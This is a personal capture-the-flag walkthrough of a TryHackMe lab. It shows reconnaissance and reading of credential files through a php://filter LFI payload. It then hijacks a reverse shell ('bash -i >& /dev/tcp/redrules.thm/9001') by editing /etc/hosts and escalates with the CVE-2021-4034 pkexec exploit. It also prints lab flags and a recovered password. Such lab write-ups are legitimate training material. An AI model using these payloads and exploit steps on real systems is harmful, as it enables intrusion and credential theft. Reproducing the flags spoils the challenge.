
Got the target IP lets start by running an nmap scan 

```
nmap -T5 -p- 10.49.189.161
Starting Nmap 7.991 ( https://nmap.org ) at 2026-12-17 11:17 +0530
Warning: 10.49.189.161 giving up on port because retransmission cap hit (2).
Stats: 0:00:19 elapsed; 0 hosts completed (1 up), 1 undergoing SYN Stealth Scan
SYN Stealth Scan Timing: About 25.54% done; ETC: 11:18 (0:00:56 remaining)
Nmap scan report for 10.49.189.161
Host is up (0.0064s latency).
Not shown: 65375 closed tcp ports (reset), 158 filtered tcp ports (no-response)
PORT   STATE SERVICE
22/tcp open  ssh
80/tcp open  http

Nmap done: 1 IP address (1 host up) scanned in 37.43 seconds

```

As port 80 is open lets also get a dirb scan done 

```
dirb http://10.49.189.161

-----------------
DIRB v2.22    
By The Dark Raver
-----------------

START_TIME: Thu Dec 17 11:20:54 2026
URL_BASE: http://10.49.189.161/
WORDLIST_FILES: /usr/share/dirb/wordlists/common.txt

-----------------

GENERATED WORDS: 4612                                                          

---- Scanning URL: http://10.49.189.161/ ----
==> DIRECTORY: http://10.49.189.161/assets/                                                                                                                                                                                                  
+ http://10.49.189.161/index.php (CODE:302|SIZE:0)                                                                                                                                                                                           
+ http://10.49.189.161/server-status (CODE:403|SIZE:278)                                                                                                                                                                                     
                                                                                                                                                                                                                                             
---- Entering directory: http://10.49.189.161/assets/ ----
(!) WARNING: Directory IS LISTABLE. No need to scan it.                        
    (Use mode '-w' if you want to scan it anyway)
                                                                               
-----------------
END_TIME: Thu Dec 17 11:21:30 2026
DOWNLOADED: 4612 - FOUND: 2

```

Well the assets directory returns nothing but as there is an index.php let us try LFI

Well after a bit of research on the php thing i found and tried a LFI it worked yay

```
http://10.49.189.161/index.php?page=php://filter/resource=/etc/passwd
```

Output:
```
root:x:0:0:root:/root:/bin/bash daemon:x:1:1:daemon:/usr/sbin:/usr/sbin/nologin bin:x:2:2:bin:/bin:/usr/sbin/nologin sys:x:3:3:sys:/dev:/usr/sbin/nologin sync:x:4:65534:sync:/bin:/bin/sync games:x:5:60:games:/usr/games:/usr/sbin/nologin man:x:6:12:man:/var/cache/man:/usr/sbin/nologin lp:x:7:7:lp:/var/spool/lpd:/usr/sbin/nologin mail:x:8:8:mail:/var/mail:/usr/sbin/nologin news:x:9:9:news:/var/spool/news:/usr/sbin/nologin uucp:x:10:10:uucp:/var/spool/uucp:/usr/sbin/nologin proxy:x:13:13:proxy:/bin:/usr/sbin/nologin www-data:x:33:33:www-data:/var/www:/usr/sbin/nologin backup:x:34:34:backup:/var/backups:/usr/sbin/nologin list:x:38:38:Mailing List Manager:/var/list:/usr/sbin/nologin irc:x:39:39:ircd:/var/run/ircd:/usr/sbin/nologin gnats:x:41:41:Gnats Bug-Reporting System (admin):/var/lib/gnats:/usr/sbin/nologin nobody:x:65534:65534:nobody:/nonexistent:/usr/sbin/nologin systemd-network:x:100:102:systemd Network Management,,,:/run/systemd:/usr/sbin/nologin systemd-resolve:x:101:103:systemd Resolver,,,:/run/systemd:/usr/sbin/nologin systemd-timesync:x:102:104:systemd Time Synchronization,,,:/run/systemd:/usr/sbin/nologin messagebus:x:103:106::/nonexistent:/usr/sbin/nologin syslog:x:104:110::/home/syslog:/usr/sbin/nologin _apt:x:105:65534::/nonexistent:/usr/sbin/nologin tss:x:106:111:TPM software stack,,,:/var/lib/tpm:/bin/false uuidd:x:107:112::/run/uuidd:/usr/sbin/nologin tcpdump:x:108:113::/nonexistent:/usr/sbin/nologin landscape:x:109:115::/var/lib/landscape:/usr/sbin/nologin pollinate:x:110:1::/var/cache/pollinate:/bin/false usbmux:x:111:46:usbmux daemon,,,:/var/lib/usbmux:/usr/sbin/nologin sshd:x:112:65534::/run/sshd:/usr/sbin/nologin systemd-coredump:x:999:999:systemd Core Dumper:/:/usr/sbin/nologin blue:x:1000:1000:blue:/home/blue:/bin/bash lxd:x:998:100::/var/snap/lxd/common/lxd:/bin/false red:x:1001:1001::/home/red:/bin/bash
```

Well lets check the blue's bash history 

```
http://10.49.189.161/index.php?page=php://filter/resource=/home/blue/.bash_history
```

Output : 
```
echo "Red rules" cd hashcat --stdout .reminder -r /usr/share/hashcat/rules/best64.rule > passlist.txt cat passlist.txt rm passlist.txt sudo apt-get remove hashcat -y
```

Its some kind of password thing ig lets actually try accessing the .reminder in blue's home dir
```
http://10.49.189.161/index.php?page=php://filter/resource=/home/blue/.reminder
```

Output: 
```
sup3r_p@s$w0rd!123
```

Found the password

For some reason thm instance got terminated so i had to start a new lab machine and get a new IP

Got the new IP

Lets ssh into blue as we have got the password

```
ssh blue@10.49.166.175
The authenticity of host '10.49.166.175 (10.49.166.175)' can't be established.
ED25519 key fingerprint is: SHA256:Jw5VYW4+TkPGUq5z4MEIujkfaV/jzH5rIHM6bxyug/Q
This key is not known by any other names.
Are you sure you want to continue connecting (yes/no/[fingerprint])? yes
Warning: Permanently added '10.49.166.175' (ED25519) to the list of known hosts.
** WARNING: connection is not using a post-quantum key exchange algorithm.
** This session may be vulnerable to "store now, decrypt later" attacks.
** The server may need to be upgraded. See https://openssh.com/pq.html
blue@10.49.166.175's password: 
Welcome to Ubuntu 20.04.4 LTS (GNU/Linux 5.4.0-124-generic x86_64)

 * Documentation:  https://help.ubuntu.com
 * Management:     https://landscape.canonical.com
 * Support:        https://ubuntu.com/advantage

  System information as of Thu 17 Dec 2026 06:21:25 AM UTC

  System load:  1.23              Processes:             134
  Usage of /:   60.9% of 8.87GB   Users logged in:       0
  Memory usage: 12%               IPv4 address for ens5: 10.49.166.175
  Swap usage:   0%

 * Strictly confined Kubernetes makes edge and IoT secure. Learn how MicroK8s
   just raised the bar for easy, resilient and secure K8s cluster deployment.

   https://ubuntu.com/engage/secure-kubernetes-at-the-edge

61 updates can be applied immediately.
6 of these updates are standard security updates.
To see these additional updates run: apt list --upgradable


The list of available updates is more than a week old.
To check for new updates run: sudo apt update

6 updates could not be installed automatically. For more details,
see /var/log/unattended-upgrades/unattended-upgrades.log

Last login: Mon Apr 24 22:18:08 2023 from 10.13.4.71

```

As we get in a message is automatically printed on the terminal 

```
blue@red:~$ Roses are Red, but violets aren’t blue, They’re purple, you dope. Now go get a clue.

blue@red:~$ Red Rules, Blue Drools!

```

Well lets have a look around

```
blue@red:~$ ls -la
total 40
drwxr-xr-x 4 root blue 4096 Aug 14  2022 .
drwxr-xr-x 4 root root 4096 Aug 14  2022 ..
-rw-r--r-- 1 blue blue  166 Dec 17 06:21 .bash_history
-rw-r--r-- 1 blue blue  220 Feb 25  2020 .bash_logout
-rw-r--r-- 1 blue blue 3771 Feb 25  2020 .bashrc
drwx------ 2 blue blue 4096 Aug 13  2022 .cache
-rw-r----- 1 root blue   34 Aug 14  2022 flag1
-rw-r--r-- 1 blue blue  807 Feb 25  2020 .profile
-rw-r--r-- 1 blue blue   16 Aug 14  2022 .reminder
drwx------ 2 root blue 4096 Aug 13  2022 .ssh

```

FOUND THE FIRST FLAG

```
blue@red:~$ cat flag1

```

Output: 

```
THM{Is_thAt_all_y0u_can_d0_blU3?}
```

Lets check the ongoing processes


```
blue@red:~$ ps -aux
USER         PID %CPU %MEM    VSZ   RSS TTY      STAT START   TIME COMMAND
root           1  0.4  0.5 167412 11448 ?        Ss   06:20   0:02 /sbin/init maybe-ubiquity
root           2  0.0  0.0      0     0 ?        S    06:20   0:00 [kthreadd]
root           3  0.0  0.0      0     0 ?        I<   06:20   0:00 [rcu_gp]
root           4  0.0  0.0      0     0 ?        I<   06:20   0:00 [rcu_par_gp]
root           5  0.0  0.0      0     0 ?        I    06:20   0:00 [kworker/0:0-events]
root           6  0.0  0.0      0     0 ?        I<   06:20   0:00 [kworker/0:0H-kblockd]
root           8  0.0  0.0      0     0 ?        I    06:20   0:00 [kworker/u4:0-events_unbound]
root           9  0.0  0.0      0     0 ?        I<   06:20   0:00 [mm_percpu_wq]
root          10  0.0  0.0      0     0 ?        S    06:20   0:00 [ksoftirqd/0]
root          11  0.0  0.0      0     0 ?        I    06:20   0:00 [rcu_sched]
root          12  0.0  0.0      0     0 ?        S    06:20   0:00 [migration/0]
root          13  0.0  0.0      0     0 ?        S    06:20   0:00 [idle_inject/0]
root          14  0.0  0.0      0     0 ?        S    06:20   0:00 [cpuhp/0]
root          15  0.0  0.0      0     0 ?        S    06:20   0:00 [cpuhp/1]
root          16  0.0  0.0      0     0 ?        S    06:20   0:00 [idle_inject/1]
root          17  0.0  0.0      0     0 ?        S    06:20   0:00 [migration/1]
root          18  0.0  0.0      0     0 ?        S    06:20   0:00 [ksoftirqd/1]
root          19  0.0  0.0      0     0 ?        I    06:20   0:00 [kworker/1:0-events]
root          20  0.0  0.0      0     0 ?        I<   06:20   0:00 [kworker/1:0H-kblockd]
root          21  0.0  0.0      0     0 ?        S    06:20   0:00 [kdevtmpfs]
root          22  0.0  0.0      0     0 ?        I<   06:20   0:00 [netns]
root          23  0.0  0.0      0     0 ?        S    06:20   0:00 [rcu_tasks_kthre]
root          24  0.0  0.0      0     0 ?        S    06:20   0:00 [kauditd]
root          25  0.0  0.0      0     0 ?        S    06:20   0:00 [khungtaskd]
root          26  0.0  0.0      0     0 ?        S    06:20   0:00 [oom_reaper]
root          27  0.0  0.0      0     0 ?        I<   06:20   0:00 [writeback]
root          28  0.0  0.0      0     0 ?        S    06:20   0:00 [kcompactd0]
root          29  0.0  0.0      0     0 ?        SN   06:20   0:00 [ksmd]
root          30  0.0  0.0      0     0 ?        SN   06:20   0:00 [khugepaged]
root          77  0.0  0.0      0     0 ?        I<   06:20   0:00 [kintegrityd]
root          78  0.0  0.0      0     0 ?        I<   06:20   0:00 [kblockd]
root          79  0.0  0.0      0     0 ?        I<   06:20   0:00 [blkcg_punt_bio]
root          80  0.0  0.0      0     0 ?        I<   06:20   0:00 [tpm_dev_wq]
root          81  0.0  0.0      0     0 ?        I<   06:20   0:00 [ata_sff]
root          82  0.0  0.0      0     0 ?        I<   06:20   0:00 [md]
root          83  0.0  0.0      0     0 ?        I<   06:20   0:00 [edac-poller]
root          84  0.0  0.0      0     0 ?        I<   06:20   0:00 [devfreq_wq]
root          85  0.0  0.0      0     0 ?        S    06:20   0:00 [watchdogd]
root          88  0.0  0.0      0     0 ?        S    06:20   0:00 [kswapd0]
root          89  0.0  0.0      0     0 ?        S    06:20   0:00 [ecryptfs-kthrea]
root          91  0.0  0.0      0     0 ?        I<   06:20   0:00 [kthrotld]
root          92  0.0  0.0      0     0 ?        I<   06:20   0:00 [acpi_thermal_pm]
root          93  0.0  0.0      0     0 ?        I<   06:20   0:00 [vfio-irqfd-clea]
root          94  0.0  0.0      0     0 ?        I<   06:20   0:00 [ipv6_addrconf]
root         103  0.0  0.0      0     0 ?        I<   06:20   0:00 [kstrp]
root         106  0.0  0.0      0     0 ?        I<   06:20   0:00 [kworker/u5:0]
root         120  0.0  0.0      0     0 ?        I<   06:20   0:00 [charger_manager]
root         159  0.0  0.0      0     0 ?        I<   06:20   0:00 [nvme-wq]
root         160  0.0  0.0      0     0 ?        I<   06:20   0:00 [nvme-reset-wq]
root         161  0.0  0.0      0     0 ?        I<   06:20   0:00 [ena]
root         162  0.0  0.0      0     0 ?        I<   06:20   0:00 [nvme-delete-wq]
root         165  0.0  0.0      0     0 ?        I    06:20   0:00 [kworker/u4:3-events_power_efficient]
root         167  0.0  0.0      0     0 ?        I<   06:20   0:00 [cryptd]
root         211  0.0  0.0      0     0 ?        I<   06:20   0:00 [kdmflush]
root         242  0.0  0.0      0     0 ?        I<   06:20   0:00 [raid5wq]
root         284  0.0  0.0      0     0 ?        I<   06:20   0:00 [kworker/0:1H-kblockd]
root         291  0.0  0.0      0     0 ?        S    06:20   0:00 [jbd2/dm-0-8]
root         292  0.0  0.0      0     0 ?        I<   06:20   0:00 [ext4-rsv-conver]
root         328  0.0  0.0      0     0 ?        I<   06:20   0:00 [kworker/1:1H-kblockd]
root         366  0.1  0.7  53304 15132 ?        S<s  06:20   0:00 /lib/systemd/systemd-journald
root         394  0.0  0.0      0     0 ?        I    06:20   0:00 [kworker/1:3-events]
root         403  0.2  0.2  21944  5952 ?        Ss   06:20   0:01 /lib/systemd/systemd-udevd
root         519  0.0  0.0      0     0 ?        I<   06:20   0:00 [kaluad]
root         520  0.0  0.0      0     0 ?        I<   06:20   0:00 [kmpath_rdacd]
root         521  0.0  0.0      0     0 ?        I<   06:20   0:00 [kmpathd]
root         522  0.0  0.0      0     0 ?        I<   06:20   0:00 [kmpath_handlerd]
root         523  0.0  0.8 280136 17948 ?        SLsl 06:20   0:00 /sbin/multipathd -d -s
root         532  0.0  0.0      0     0 ?        S<   06:20   0:00 [loop0]
root         536  0.0  0.0      0     0 ?        S<   06:20   0:00 [loop1]
root         540  0.0  0.0      0     0 ?        S<   06:20   0:00 [loop2]
root         541  0.0  0.0      0     0 ?        S<   06:20   0:00 [loop3]
root         544  0.0  0.0      0     0 ?        S    06:20   0:00 [jbd2/nvme0n1p2-]
root         545  0.0  0.0      0     0 ?        I<   06:20   0:00 [ext4-rsv-conver]
systemd+     566  0.0  0.3  90196  6192 ?        Ssl  06:20   0:00 /lib/systemd/systemd-timesyncd
root         568  0.0  0.0      0     0 ?        I    06:20   0:00 [kworker/0:4-events]
systemd+     596  0.0  0.3  26580  7524 ?        Ss   06:21   0:00 /lib/systemd/systemd-networkd
systemd+     604  0.0  0.5  23732 11964 ?        Ss   06:21   0:00 /lib/systemd/systemd-resolved
root         619  0.0  0.4 239280  9172 ?        Ssl  06:21   0:00 /usr/lib/accountsservice/accounts-daemon
root         620  0.0  0.8 1233140 16924 ?       Ssl  06:21   0:00 /usr/bin/amazon-ssm-agent
root         626  0.0  0.1   6816  3024 ?        Ss   06:21   0:00 /usr/sbin/cron -f
message+     627  0.0  0.2   7612  4824 ?        Ss   06:21   0:00 /usr/bin/dbus-daemon --system --address=systemd: --nofork --nopidfile --systemd-activation --syslog-only
root         642  0.0  0.1  81824  3668 ?        Ssl  06:21   0:00 /usr/sbin/irqbalance --foreground
root         645  0.0  0.9  29668 18500 ?        Ss   06:21   0:00 /usr/bin/python3 /usr/bin/networkd-dispatcher --run-startup-triggers
syslog       651  0.0  0.2 224344  5100 ?        Ssl  06:21   0:00 /usr/sbin/rsyslogd -n -iNONE
root         652  0.5  1.9 875652 38384 ?        Ssl  06:21   0:02 /usr/lib/snapd/snapd
root         661  0.0  0.3  16620  7592 ?        Ss   06:21   0:00 /lib/systemd/systemd-logind
root         664  0.0  0.6 394744 13608 ?        Ssl  06:21   0:00 /usr/lib/udisks2/udisksd
daemon       674  0.0  0.1   3796  2268 ?        Ss   06:21   0:00 /usr/sbin/atd -f
root         692  0.0  0.1   5600  2236 ttyS0    Ss+  06:21   0:00 /sbin/agetty -o -p -- \u --keep-baud 115200,38400,9600 ttyS0 vt220
root         699  0.0  0.0   5828  1752 tty1     Ss+  06:21   0:00 /sbin/agetty -o -p -- \u --noclear tty1 linux
root         706  0.0  1.0 107916 20784 ?        Ssl  06:21   0:00 /usr/bin/python3 /usr/share/unattended-upgrades/unattended-upgrade-shutdown --wait-for-signal
root         709  0.0  0.5 237984 10524 ?        Ssl  06:21   0:00 /usr/lib/policykit-1/polkitd --no-debug
root         727  0.0  0.3  12180  6788 ?        Ss   06:21   0:00 sshd: /usr/sbin/sshd -D [listener] 0 of 10-100 startups
root         757  0.0  0.8 193452 17900 ?        Ss   06:21   0:00 /usr/sbin/apache2 -k start
www-data     762  0.0  0.3 193848  7920 ?        S    06:21   0:00 /usr/sbin/apache2 -k start
www-data     763  0.0  0.3 193848  7920 ?        S    06:21   0:00 /usr/sbin/apache2 -k start
www-data     764  0.0  0.3 193848  7920 ?        S    06:21   0:00 /usr/sbin/apache2 -k start
www-data     765  0.0  0.3 193848  7920 ?        S    06:21   0:00 /usr/sbin/apache2 -k start
www-data     772  0.0  0.3 193848  7920 ?        S    06:21   0:00 /usr/sbin/apache2 -k start
root         805  0.1  1.2 1316408 25852 ?       Sl   06:21   0:00 /usr/bin/ssm-agent-worker
root         866  0.0  0.4  13932  9104 ?        Ss   06:21   0:00 sshd: blue [priv]
blue         955  0.0  0.4  18384  9528 ?        Ss   06:21   0:00 /lib/systemd/systemd --user
blue         957  0.0  0.1 168768  3488 ?        S    06:21   0:00 (sd-pam)
blue        1080  0.0  0.3  14064  6040 ?        S    06:21   0:00 sshd: blue@pts/0
blue        1081  0.0  0.2   8276  5172 pts/0    Ss   06:21   0:00 -bash
red         1361  0.0  0.1   6972  2568 ?        S    06:27   0:00 bash -c nohup bash -i >& /dev/tcp/redrules.thm/9001 0>&1 &
root        1378  0.0  0.0      0     0 ?        I    06:27   0:00 [kworker/0:1-events]
root        1393  0.0  0.0      0     0 ?        I    06:27   0:00 [kworker/0:2]
root        1394  0.0  0.0      0     0 ?        I    06:27   0:00 [kworker/u4:1-events_unbound]
red         1427  0.0  0.1   6972  2524 ?        S    06:28   0:00 bash -c nohup bash -i >& /dev/tcp/redrules.thm/9001 0>&1 &
root        1432  0.0  0.0   2608   532 ?        Ss   06:28   0:00 /bin/sh /usr/lib/apt/apt.systemd.daily install
root        1436  0.0  0.0   2608  1624 ?        S    06:28   0:00 /bin/sh /usr/lib/apt/apt.systemd.daily lock_is_held install
root        1467 85.2  5.0 269568 101356 ?       Rl   06:28   0:16 /usr/bin/python3 /usr/bin/unattended-upgrade
root        1480  0.0  0.1  21944  3660 ?        S    06:28   0:00 /lib/systemd/systemd-udevd
root        1481  0.0  0.1  21944  3660 ?        S    06:28   0:00 /lib/systemd/systemd-udevd
blue        1482  0.0  0.1   9080  3556 pts/0    R+   06:28   0:00 ps -aux

```

So we’re going to edit the hosts file to get a reverse shell on the red machine:

We don’t have permission to edit the file using “vim” or “nano” , so we use:

```
echo "<our-ip> redrules.thm" >>/etc/hosts
```

Then we enable port 9001 for listening and wait for the user to try to connect again. And — abracadabra — we get a shell!

Found the flag 2

```
THM{Y0u_won't_mak3_IT_furTH3r_th@n_th1S}
```

Now let’s get the root flag (“__Privesc__”):
I found a pkexec tool with the SUID bit inside the .git folder!
I tried to change the red user’s password, but sadly we must authenticate as root.

I tried to look for the version of pkexec using:
```
./pkexec — — version
```

I searched Google for privesc CVEs related to this version and found CVE-2021–4034. This is the link to the Python exploit:

```
https://github.com/Almorabea/pkexec-exploit/blob/main/CVE-2021-4034.py
```

In the last line of the exploit, change the path of pkexec to: /home/red/.git/pkexec:

```
libc.execve(b’/home/red/.git/pkexec’, c_char_p(None), environ_p)
```

On the target system:

```
python3 CVE-2021–4034.py
```

GOT the root shell

FOUND THE THIRD FLAG 

```
THM{Go0d_Gam3_Blu3_GG}
```



